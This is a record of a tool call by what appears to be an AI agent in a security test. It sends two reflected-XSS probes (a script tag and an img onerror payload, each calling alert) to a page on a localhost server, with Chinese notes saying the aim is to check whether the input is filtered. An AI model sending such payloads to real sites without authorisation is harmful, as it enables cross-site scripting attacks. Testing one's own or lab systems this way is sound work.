# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"probe_script_tag","params":{"method":"GET","query":{"name":"\u003cscript\u003ealert('XSS')\u003c/script\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"测试 script 标签是否被过滤或原样输出","tool_name":"do_http_request"},{"identifier":"probe_img_onerror","params":{"method":"GET","query":{"name":"\u003cimg src=x onerror=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"测试 img onerror 矢量是否原样输出","tool_name":"do_http_request"}],"identifier":"probe_payload_vectors"}
```

